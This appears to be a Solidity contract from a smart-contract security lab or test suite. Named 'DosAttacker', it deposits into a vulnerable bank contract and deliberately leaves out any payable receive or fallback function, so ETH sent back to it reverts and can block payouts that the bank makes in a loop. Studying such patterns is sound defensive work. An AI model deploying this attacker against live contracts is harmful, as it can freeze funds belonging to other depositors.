// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVulnerableBank {
    function deposit() external payable;
}

contract DosAttacker {
    IVulnerableBank public immutable bank;

    constructor(address _bank) {
        bank = IVulnerableBank(_bank);
    }

    function joinAsDepositor() external payable {
        bank.deposit{value: msg.value}();
    }

    // No payable receive() / fallback() defined, so any ETH sent
    // to this contract via .call{value: ...}("") fails and reverts.
}